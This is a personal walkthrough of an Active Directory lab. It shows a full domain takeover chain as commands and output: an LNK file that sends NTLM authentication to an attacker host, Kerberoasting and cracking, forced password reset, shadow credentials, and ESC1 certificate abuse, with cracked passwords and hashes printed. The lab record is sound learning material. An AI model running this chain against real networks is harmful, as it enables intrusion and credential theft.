# Attacktive Directory
- Platform:  HACKSMARTER
- Link: https://www.hacksmarter.org/courses/f45b3f86-5535-41c1-8f39-eb728b54132f/take/orion
- OS: 
- Tags: AD

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.



### Preview
![](assets/Pasted%20image%2020261230115155.png)


DOMAIN=orion.local
IP=10.0.0.5
USER=
PASS=
## Enumeration 

### Nmap for the IT Workstation

```
nmap -p135,139,445,3389 -sCV  -Pn  -sT  $IP -T4 --min-rate 4000
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-30 13:01 +0800
Nmap scan report for 10.0.0.6
Host is up (0.38s latency).

PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server
|_ssl-date: TLS randomness does not represent time
| rdp-ntlm-info: 
|   Target_Name: ORION
|   NetBIOS_Domain_Name: ORION
|   NetBIOS_Computer_Name: WS-IT
|   DNS_Domain_Name: orion.local
|   DNS_Computer_Name: WS-IT.orion.local
|   DNS_Tree_Name: orion.local
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-30T05:01:57+00:00
| ssl-cert: Subject: commonName=WS-IT.orion.local
| Not valid before: 2026-10-02T15:45:35
|_Not valid after:  2027-04-03T15:45:35
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.99%I=7%D=12/30%Time=6B349035%P=aarch64-unknown-linux-g
SF:nu%r(TerminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08
SF:\0\x02\0\0\0");
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_nbstat: NetBIOS name: WS-IT, NetBIOS user: <unknown>, NetBIOS MAC: 12:ff:c6:c8:ce:01 (unknown)
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-12-30T05:01:57
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 71.47 seconds


```

### SMBMAP

```
smbmap -H $IP -u 'guest'

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 1 authenticated session(s)                                                          
                                                                                                                             
[+] IP: 10.0.0.6:445    Name: 10.0.0.6                  Status: Authenticated
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        ADMIN$                                                  NO ACCESS       Remote Admin
        C$                                                      NO ACCESS       Default share
        Company                                                 NO ACCESS       Company documents - all staff
        x                                                    READ ONLY       Remote IPC
        IT                                                      NO ACCESS       IT admins only
        Uploads                                                 READ, WRITE     Public Upload Share
[*] Closed 1 connections                                                                                  

```

##### Nothing in  IPC$

#### Get some information from the Uploads share file

```
 get README.txt -
Orion Corp - Public Upload Share
=================================

This share is provided for staff to drop files for the IT department
(scanned documents, logs, screenshots, driver files, etc.).

GUIDELINES
----------
- Files placed here are collected and processed by IT daily.
- Do NOT store sensitive or personal data in this folder.
- Files older than 30 days are automatically removed.
- For urgent requests, contact the helpdesk: helpdesk@orion.local

Thank you,
Orion Corp IT Operationsgetting file \README.txt of size 509 as - (0.4 KiloBytes/sec) (average 0.4 KiloBytes/sec)
smb: \> 

```

#### Since it's writable, I am trying to NTML_Theft.py it. I've tried it for a while, but it's doesn't work for me this time. So I try Slinky module. it works.

```
nxc smb $IP -u 'guest' -p '' -M slinky -o SERVER=192.168.211.2 NAME=0xB1rd SHARES=Uploads
/usr/lib/python3/dist-packages/lsassy/impacketfile.py:90: SyntaxWarning: 'return' in a 'finally' block
  return True
SMB         10.0.0.6        445    WS-IT            [*] Windows 11 / Server 2025 Build 26100 x64 (name:WS-IT) (domain:orion.local) (signing:True) (SMBv1:None)                                                                                                                                                          
SMB         10.0.0.6        445    WS-IT            [+] orion.local\guest: 
SMB         10.0.0.6        445    WS-IT            [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
SMB         10.0.0.6        445    WS-IT            [*] Enumerated shares
SMB         10.0.0.6        445    WS-IT            Share           Permissions     Remark
SMB         10.0.0.6        445    WS-IT            -----           -----------     ------
SMB         10.0.0.6        445    WS-IT            ADMIN$                          Remote Admin
SMB         10.0.0.6        445    WS-IT            C$                              Default share
SMB         10.0.0.6        445    WS-IT            Company                         Company documents - all staff
SMB         10.0.0.6        445    WS-IT            IPC$            READ            Remote IPC
SMB         10.0.0.6        445    WS-IT            IT                              IT admins only
SMB         10.0.0.6        445    WS-IT            Uploads         READ,WRITE      Public Upload Share
SLINKY      10.0.0.6        445    WS-IT            [+] Found writable share: Uploads
SLINKY      10.0.0.6        445    WS-IT            [+] Created LNK file on the Uploads share

```

```
ORION\b.williams
[SMB] NTLMv2-SSP Hash     : b.williams::ORION:18a819eb63a1105e:18CAE012F9721C94CDFBDD1663247F32:010100000000000000B269566198DD018D748A5567381A960000000002000800520053004800480001001E00570049004E002D004E00350054003300480044005200320051004700460004003400570049004E002D004E0035005400330048004400520032005100470046002E0052005300480048002E004C004F00430041004C000300140052005300480048002E004C004F00430041004C000500140052005300480048002E004C004F00430041004C000700080000B269566198DD01060004000200000008003000300000000000000000000000002000001C331DA9556B5BBCB2D47AC602BD60EC9EDE25D564F34CEAA55D30DA449EC08D0A001000000000000000000000000000000000000900240063006900660073002F003100390032002E003100360038002E003200310031002E0032000000000000000000 


john hash_ntlm --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (netntlmv2, NTLMv2 C/R [MD4 HMAC-MD5 32/64])
Will run 5 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
williams123      (b.williams)     
1g 0:00:00:00 DONE (2026-12-30 13:29) 11.11g/s 3640Kp/s 3640Kc/s 3640KC/s 24782478..01diva
Use the "--show --format=netntlmv2" options to display all of the cracked passwords reliably
Session completed. 

```


DOMAIN=orion.local
IP=10.0.0.5
USER=b.williams
PASS=williams123

#### BloodHound and search for As-rep and Kerbroasting

```
impacket-GetUserSPNs $DOMAIN/$USER:"$PASS" -dc-ip $IP -request > kerberoast.txt



cat kerb.txt      
$krb5tgs$23$*svc-onboarding$ORION.LOCAL$orion.local/svc-onboarding*$8b93a78b8f46e7143d5bdab51a86013d$c8167bedb5f8afa9481b7c5ac47f49609bd7d6a4d01119e98d799b2d8659f7dbf7326fd3d57abc666dfb45a448aafc058917a10b184e41b61eb48f3da1d5bbdf59854af3e67b2aaf40a997ea6b40515d808d4d5fc024abe158dfaef5ccd4773c77daf5ae4dae1f3279ea205b6c277499e03bb1b31f9b94db73d1098dab696bb25968b731651b1728d57a5f8b67c5ae2d1e25ceeb87257f3de82f7d00edc74d7b5b9b2a28a8d9ae6757b901d27dcf9549ca5195403a2fbfba5dfd80a5b8b4627b4b2908493d0f4988b045cf669172c0778e5e0ff000ba958aff2dcd67b8de3f06ead5ef8b34d4ddb1dbd3e576dbb04a2fd1e34538a21ec64fc0104da5136b1e55cabb252eb468095eecfb3a6147766bfb8bbca4fce3fe9fbfabcaf9ec5ec5e32b10dbf1a75f1de3660a9474c2c6d208df0128bc218a0ffdd6a70880b6bf980f0663e83a16bbf162deea669f59ae3a7fe7e134d51639553f55ed33ca8594f13ffc01ba5ca9284ebd1bae9777f05fe5d60ec999c337da177ab409c08f53d8f7c044ffa1b7d8755cb2e3524237d3d323886e553499ae0f423057aa8067e2212449908b733a194747e2e1e056dd708d25205e245745159e804c4f4b5cc8827956ce5cd08e19213180b2ed990de1aae446efed966214b0387fb87eeb52ee42c00536ca8c4e5e7853b428366fdba88b68f451a00aef9b91445430da670a7712fe6343a8bf678b37266b9cd79f3d771c355bb302c03b212d64a9a4465eaa1010f4c27f4ae5b41ed6ac3337d5ce3aacfdc59b15e2820e43ae58ec9ea35d70607ea2d3a7bf16060e2f3db5d833f8e5f476d7a839cb2bc518f9c740e249ec3e2657df67cb18281be0b8c7a585a89e927765264ca8ba546b5fe1d35d5ee7aa7642af6ae5178843c0d8a2becdeadb8ec6ab7c4a17404441d591ba8fc0ff2a9c8932a94171974cf619652dbd0033d0da595587f6cab5c9cc2c3aacd478ccec4ae0a78a314551a79516c21024e8c92ffc715472249f9e0831e47813197592c80ebf3b67e60c7fe8e59abcf3a525e5a8fb4a2ece1d918064fa8833a1f803dab10cd9fa3fc408097418dbbbfcb42da95ab6d124896aab8d8932c0da900813afd342862e407490f6a5ca1c611598f9c2f0c41cda0cf1d5e70779a912a32f5af4b67dd77d522ad85a3a2cfa86512f08a22132f91aa89591dd733f1dafa3ac8975c8d2c60e2b8927a7eb21df17202831a11cc2c4efb39775466ee18304a6fe02611a8d4b4450c2b40e7ee56ef4eff51daa3e78885badd9ff6084e8db69577560d5c267cda2b14ea6109d079a4af4417b781e8e0c90f0a048c13e0f6e6bc66657bb51174cf81f43b63f632a90d255afbcade768a3c488a835527d1721a4847a704af0ac13e482c54d68c69eb3b304983ce06dfa200f7bbbb704402c62ef52b871389420bdbade6221b5210ff80edf437d116b7c8184443e5f06e2c5c0642b7717
                                                                                                               
```


### Crack the kerb

```
john kerb.txt --wordlist=/usr/share/wordlists/rockyou.txt 
Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4])
Will run 5 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
password2510     (?)     
1g 0:00:00:00 DONE (2026-12-30 14:09) 2.564g/s 3780Kp/s 3780Kc/s 3780KC/s pink918..mosneag
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 

```

```
DOMAIN=orion.local
IP=10.0.0.5
USER=svc-onboarding
PASS=password2510
```


### The privilege from svc-onboarding 

![](assets/Pasted%20image%2020261230141056.png)

![](assets/Pasted%20image%2020261230141305.png)

##### We are from User svc-onboarding . it seems we can exploit the 3 acounts. But only the S.mitchell got outbound right. And  s.mitchell can exploit two accounts. But only the D.miller caught my interest, becasue it got the Remote right. So the attack route should be:


```
svc-onboarding -> s.mitchell -> d.miller
```

#### Change s.mitchell password

```
nxc smb "$IP" -u "$USER" -p "$PASS" -M change-password -o USER="$TUSER" NEWPASS=NewPass123!
/usr/lib/python3/dist-packages/lsassy/impacketfile.py:90: SyntaxWarning: 'return' in a 'finally' block
  return True
SMB         10.0.0.5        445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:orion.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.0.0.5        445    DC01             [+] orion.local\svc-onboarding:password2510 
SMB         10.0.0.5        445    DC01             [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
CHANGE-P... 10.0.0.5        445    DC01             [+] Successfully changed password for s.mitchell

```

```
DOMAIN=orion.local
IP=10.0.0.5
USER=s.mitchell
PASS=NewPass123!
TUSER=d.miller
```

#### GenericWrite

```
bloodyad -d $DOMAIN -u $USER -p $PASS --host $IP set object $TUSER servicePrincipalName -v "fake/spn.$DOMAIN"
[+] d.miller's servicePrincipalName has been updated

```

```
impacket-GetUserSPNs orion.local/b.williams:'williams123' -dc-ip 10.0.0.5 -request -outputfile kerb.txt

Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName         Name            MemberOf                                          PasswordLastSet             LastLogon  Delegation 
---------------------------  --------------  ------------------------------------------------  --------------------------  ---------  ----------
HTTP/onboarding.orion.local  svc-onboarding  CN=Helpdesk Operators,OU=Orion,DC=orion,DC=local  2026-10-07 03:30:28.048542  <never>               
fake/spn.$DOMAIN             d.miller                                                          2026-10-04 02:00:55.332788  <never>               



[-] CCache file is not found. Skipping...
                                                                                                                                                            
┌──(kali㉿kali)-[~/…/oscp-walkthroughs/AD/Orion_Corp/test]
└─$ ls
kerb.txt
                                                                                                                                                            
┌──(kali㉿kali)-[~/…/oscp-walkthroughs/AD/Orion_Corp/test]
└─$ cat kerb.txt
$krb5tgs$23$*svc-onboarding$ORION.LOCAL$orion.local/svc-onboarding*$40de637e382243790b87b056d5314815$62258308c382f010b67a853b96d915f195621bd2bb4d8e6961b2b4fcda2353ccd169b2c37d212770e8e0adbafe2c3356b1b04cadb052e8b45501f5f1e42cd4a6b76386e63d2bbaf2c1231bf8ef5b670bacecb9369886cc9c04f73c194981170810c54a3194cbe10d030fa68809c10d779066932c06852750fb13deaa65c475449f269212ef451c7e35b6824ed81f94e5e0ceffca10b8d6647875a9c301ee55e5bb0069b485782e2d0c9d704d8217ea79b8112b76f45cbe995a14a408519aa503a2e8bfaaaef7b8de43090d2271852d5ab49e515a547052678ae1b799086e6de996cdd1e3dddd06ebc80c0e0bacf652afc4dd004c91cf40c651530c07a51fe7b3e07fcc67719b7d4dead81109361928944f7ff5b66d0009e60b2bf36876b64af324afb45a259c06860a01e0151462dc4e17ea186e70f9f44bf2a315ff3076c2590c37351f0dd43407f5293233979e72ef3171717cd88e229dba32fc8b1480ce2ff43fe69640d11877574d033a8bfb8d32db360e5f5b9c489c0703d57cadfda541614c6b635748633e67f4ea82d603da85db121f52d4126ff65068903232a6621640eeae86e0c72241863e05faa55989d9e44ded50cf23db84f563c65618ab77f482927faeefd782cdeb0062b2309b30973252c6dbc66de3d68bab2f55ad0a69959773c23dcdefe5afc266ef42a52332cef6c97d64aecd379b4b852508a8019695587da13c536c29148c1ffd8919e36ac1b4bf4e3de26d83d0348a63da24af90ef57a6c4a62755ec4d07102483f9c6f7fbf17b5a2b4349f8cbe582a00d119f7be6d27c4cda9550a146f915021e25c9f716d04a2d5362ef3f52593c5bab93a2c692d34af64509f742c1a68d0c96041eee1bb232760ca03736edfc75a8c31c18896a23018549be42d35f042cb9a2007c58bd0f99a94e0adec9d0cd757eaf8a1e666ac76ca56b0c6160a2a98ba333cb0094afec40b06e99c3a03e8ae731b9bdd9c257b65606c848471d2c592b0fdcfbc78e24349eb6a6d9be7e699fd57e86c84aa4f3acc5d848255202f265b79bb0d8b042784311bbb6c399713ec1ed88a001ccb6ae11863da94dd1d2cba2b686792d0a490d44daf0ab44db23dd51a8a5260d1c7ff3c14f373af87f4f59f733cdecd3f15c9b5af7a4f70ef750e17160cf786ed7b03adc3d0b4648e48ed729d9921ec9ae2d5f28f07817a797b8e2308ec7fd7737e8f55bec040bc5560aca0c1d829a17ef6f065bb6beb4f52261b0b08c05c7c27ea6b57ae29770830ce2556dfedf18c08c92aee35a0e8cd953869ab5ffbf77878a57cb55946179d4d7f2d0d9256f2a3a9fb0ce342197517c129434b0a1dcd12b031dc66ca9003b32bcd6b3052c4723307b89529249125276508f0f2393a14b4cea6a39a59366aec93ff0ec5c9c0247e255df3585526430361389966fe205aeacf20091217c0642ebced077b281d3e8d6c6bce39ea248af7b76
$krb5tgs$18$d.miller$ORION.LOCAL$*orion.local/d.miller*$5e1625823ca7fc8cd47d286b$a1a0cc9f624831949ccfc6f607a10bc359d180d3e9406aef1a5b19559e605aaf50132d177a904786f526c0483802acf7bf80438b9ba34e489a8a1d1c0bd9231460ac5067be20fb78e2151900d4a60b75e8c72f2b8cb662b2906c49e98438db387d41ff8627744b3da3aff2b55ec8e2fca8e3324576a5f3120ffbee982e17a83b139f4525af6a546cbecbcfe894a1a3eed39c61cbaef860c0e1b2c377d0b59b9c206aca98fe908a0fd70c99d413236dd3b5a6aebe6b3054e5e5b581f0a815ac8920c8f6c8cf98c28c55823a98b98e64f10fa301c7f21cf7ffd9d5ddff7b5980eb6c97d55cedf9ecd97b191fe39c3909ef77ca82ccc6c13291d8ce8cd2189f32691a7e75a713e07458721563cd8563d5939fd467f149f4b46c702716483dcdaa50ee7c67975e50e43b5a882aa83d816a8ae8c8fd57a939d3e90cf73be7ecd9f75a6f9417043bd9bbdd0a3be365b68ddeb44aa6151188ab5d348290a1dc6d55b143d205c5701db3951def80a5db4cb4f643e3a93b84384bca20bbd69d27d4eb91766e4bb17021106addce8eeade7ceca08177497acc7f63143f5f78068c73ca0d5c6cf45d06f0ee979dcb9e7d4a189c4fc67f7fe4f0748de3b0af40e17766131c408e85f82c9124dfc48864539f25016dce4c44a3631472dcae8bb486c18db79ba298c81db44e6fe0a05beeb69b12b25a15b09dc102983ca5d6b37cd1abf69404dce5bfc7c4505949782395b12889d65f1484c9fd63f8eae41890d3aa8392a5c7aa69408eec870f71b4f4f87c5200d97d12d4f8e6168f1817fe987af80a30b1f6062331e435e2160e505fa08c734e5703d31aeec96e7119633d2bd9db6c30c44a4d508f8915455b63324c2e6528c0425fa64cc5e6dc77026da64ab6a65929e482cd054e734e9a05d10bc86977976768f94d5ddf209e720d15a71235157742964bd6ea62694a157accdbfd2a18972b9ee879066f0690acac801aa079469f6eb2c7e6fae25a157c346ecda90044d61f2a1e4fc854e00c42e8a1853c521b60bfa9340e8a9c35e1fcabd53491cdb336dce277f995e36e6ae3a2414b1c84d41c3b9b33badd015b34288bb35c578681f58b0daada4d36eb23bdb63f0e6d6a287b5295ab2c22ff46558be68f4a952236e9ff3ff111e2bc58837d6c05fe45f8567df7d81bf9d69050faee74e829d981bc14cc8c7921490e04fbf42c03a6cec9290f1384ffb38b47e9855cbac7d71eee3ce053dfdcfd864f1e82f01cf3345b19df47b4e01feda7548a31eefc5e2e6f7911358a5f98a94d6f351a2c938f4bed78dfca421c3e9fa8f493babdc458735855fdbfd9e3a621d29dfef71d1a0b4c5dbb5dc6b0d8b2315907db5842e18b904eb99928cd14f1be0b2579d5b310373eeed8d8a574eaa6c68f3f418e27987693874ab3c071a7c947a10a474aead73a006cd9596efa35f3ddf457efaa98f0b4a75fc291634a8e87de14d5a3181b5b93601f7f393ed8609ecb8dec7d450144

```
#### Fail to crack, So I turn into anther account: M.White

```
d.miller:????
```

![](assets/Pasted%20image%2020261231182406.png)

```
DOMAIN=orion.local
IP=10.0.0.5
USER=s.mitchell
PASS=NewPass123!
TUSER=m.white
```

#### In this lab, the kerbroasting can't be cracked for me. So I learn the other way

```
certipy-ad shadow auto -u 's.mitchell@orion.local' -p 'NewPass123!' -account 'm.white' -dc-ip 10.0.0.5
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting user 'm.white'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '48ba1955c73d4aaaa27639775cb2b778'
[*] Adding Key Credential with device ID '48ba1955c73d4aaaa27639775cb2b778' to the Key Credentials for 'm.white'
[*] Successfully added Key Credential with device ID '48ba1955c73d4aaaa27639775cb2b778' to the Key Credentials for 'm.white'
[*] Authenticating as 'm.white' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'm.white@orion.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'm.white.ccache'
[*] Wrote credential cache to 'm.white.ccache'
[*] Trying to retrieve NT hash for 'm.white'
[*] Restoring the old Key Credentials for 'm.white'
[*] Successfully restored the old Key Credentials for 'm.white'
[*] NT hash for 'm.white': 1b4f4e8d871ad063ffded46cc620bbf6
                                                                                                                                                            
┌──(kali㉿kali)-[~/git/oscp-walkthroughs/AD/Orion_Corp]
└─$ 

```


## Initial Access 

```
DOMAIN=orion.local
IP=10.0.0.6
USER=m.write
HASH='1b4f4e8d871ad063ffded46cc620bbf6'
```
#### mind the target machine is the work station one and test with this tool


```nxc winrm 10.0.0.6 -u 'm.white' -H '1b4f4e8d871ad063ffded46cc620bbf6'

WINRM       10.0.0.6        5985   WS-IT            [*] Windows 11 / Server 2025 Build 26100 (name:WS-IT) (domain:orion.local) 
WINRM       10.0.0.6        5985   WS-IT            [+] orion.local\m.white:1b4f4e8d871ad063ffded46cc620bbf6 (Pwn3d!)
WINRM       10.0.0.6        5985   WS-IT            [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
WINRM       10.0.0.6        5985   WS-IT            [-] Neo4J does not seem to be available on bolt://127.0.0.1:7687.

```


## Post Exploitation 

####  Two commands to get the history file

```
(Get-PSReadlineOption).HistorySavePath  
C:\Users\m.white\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ServerRemoteHost_history.txt
```

```
cd C:\Users\m.white\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine
*Evil-WinRM* PS C:\Users\m.white\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine> dir


    Directory: C:\Users\m.white\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         10/3/2026   4:06 PM            417 ConsoleHost_history.txt


*Evil-WinRM* PS C:\Users\m.white\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine> type ConsoleHost_history.txt
Get-Process
Get-ChildItem C:\Shares
cd C:\Shares\IT
dir
ipconfig /all
Test-Connection DC01
$cred = New-Object System.Management.Automation.PSCredential('ORION\m.reeves', (ConvertTo-SecureString 'Pa$$word!123' -AsPlainText -Force))
Invoke-Command -ComputerName WS-IT -Credential $cred -ScriptBlock { whoami }
net use Z: \\WS-IT\IT /user:ORION\m.reeves Pa$$word!123
Get-EventLog -LogName System -Newest 10
cls
exit
*Evil-WinRM* PS C:\Users\m.white\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine> 

```

#### obtain new credential

```
m.reeves Pa$$word!123
```

#### But it looks like have the same privilege as the m.white. But m.reeves get access to the c:\shares file

![](assets/Pasted%20image%2020261231190808.png)

#### After a few searching work , I can access to the credential

```
*Evil-WinRM* PS C:\Users\m.reeves\Documents> cd c:\
*Evil-WinRM* PS C:\> cd shares
*Evil-WinRM* PS C:\shares> dir


    Directory: C:\shares


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         10/3/2026   8:10 PM                Company
d-----         10/3/2026   7:56 PM                IT
d-----        12/30/2026   5:27 AM                Uploads


*Evil-WinRM* PS C:\shares> cd IT
*Evil-WinRM* PS C:\shares\IT> dir


    Directory: C:\shares\IT


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         10/3/2026   7:58 PM                Docs
d-----         10/3/2026   4:22 PM                Logs
d-----         10/3/2026   7:55 PM                Scripts
d-----         10/3/2026   7:56 PM                Tools

```

```
cat Publish-CRL.ps1

# --- Service account credentials (used to connect to the CA) --- $caUser = "ORION\svc-pki" $caPass = ConvertTo-SecureString 'Pki@Orion2026!' -AsPlainText -Force $caCred = New-Object System.Management.Automation.PSCredential($caUser, $caPass)
```

```
svc-pki:Pki@Orion2026!
```
## Privilege Escalation 

#### Thought BH, I know the new account can try Certificate exploit
![](assets/Pasted%20image%2020261231191802.png)

```
DOMAIN=orion.local
IP=10.0.0.5
USER=svc-pki
PASS='Pki@Orion2026!'
```

```
certipy-ad find -u 'svc-pki' -p 'Pki@Orion2026!' -dc-ip 10.0.0.5 -vulnerable -stdout
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 19 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'orion-DC01-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'orion-DC01-CA'
[*] Checking web enrollment for CA 'orion-DC01-CA' @ 'DC01.orion.local'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : orion-DC01-CA
    DNS Name                            : DC01.orion.local
    Certificate Subject                 : CN=orion-DC01-CA, DC=orion, DC=local
    Certificate Serial Number           : 10CEC7AA2F7D31AD4064CBA0BF227013
    Certificate Validity Start          : 2026-10-03 16:25:15+00:00
    Certificate Validity End            : 2031-10-03 16:35:14+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : ORION.LOCAL\Administrators
      Access Rights
        ManageCa                        : ORION.LOCAL\Administrators
                                          ORION.LOCAL\Domain Admins
                                          ORION.LOCAL\Enterprise Admins
        ManageCertificates              : ORION.LOCAL\Administrators
                                          ORION.LOCAL\Domain Admins
                                          ORION.LOCAL\Enterprise Admins
        Enroll                          : ORION.LOCAL\Authenticated Users
Certificate Templates
  0
    Template Name                       : OrionAuth
    Display Name                        : OrionAuth
    Certificate Authorities             : orion-DC01-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 5 years
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2026-10-06T15:42:14+00:00
    Template Last Modified              : 2026-10-06T15:43:10+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : ORION.LOCAL\svc-pki
                                          ORION.LOCAL\Domain Admins
                                          ORION.LOCAL\Enterprise Admins
      Object Control Permissions
        Owner                           : ORION.LOCAL\Administrator
        Full Control Principals         : ORION.LOCAL\Domain Admins
                                          ORION.LOCAL\Enterprise Admins
        Write Owner Principals          : ORION.LOCAL\Domain Admins
                                          ORION.LOCAL\Enterprise Admins
        Write Dacl Principals           : ORION.LOCAL\Domain Admins
                                          ORION.LOCAL\Enterprise Admins
        Write Property Enroll           : ORION.LOCAL\Domain Admins
                                          ORION.LOCAL\Enterprise Admins
    [+] User Enrollable Principals      : ORION.LOCAL\svc-pki
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.

```

### ESC1   exploit

```
certipy-ad req -u "svc-pki" -p 'Pki@Orion2026!' -dc-ip 10.0.0.5 -target 'dc01.orion.local' -ca "orion-DC01-CA" -template "OrionAuth" -upn "administrator@orion.local" -sid "S-1-5-21-285037524-3800758587-3641439792-500"
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 43
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@orion.local'
[*] Certificate object SID is 'S-1-5-21-285037524-3800758587-3641439792-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'

```

```
certipy-ad auth -pfx administrator.pfx -dc-ip "$IP"
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@orion.local'
[*]     SAN URL SID: 'S-1-5-21-285037524-3800758587-3641439792-500'
[*]     Security Extension SID: 'S-1-5-21-285037524-3800758587-3641439792-500'
[*] Using principal: 'administrator@orion.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@orion.local': aad3b435b51404eeaad3b435b51404ee:54c9fa5ad8849c9414602fe021314d49

```
## Flags  

**Try youself**
## Takeaway 

#### In this lab. The kerb.txt is not cracked in 13100. There will be different modes in the exam

```
- `$krb5tgs$23$` 对应 `-m 13100`
- `$krb5tgs$18$` 对应 `-m 19700`
- `$krb5tgs$17$` 对应 `-m 19600`
```
## References

- https://blog.wirehawksecurity.com/posts/orion/#access-as-mreeves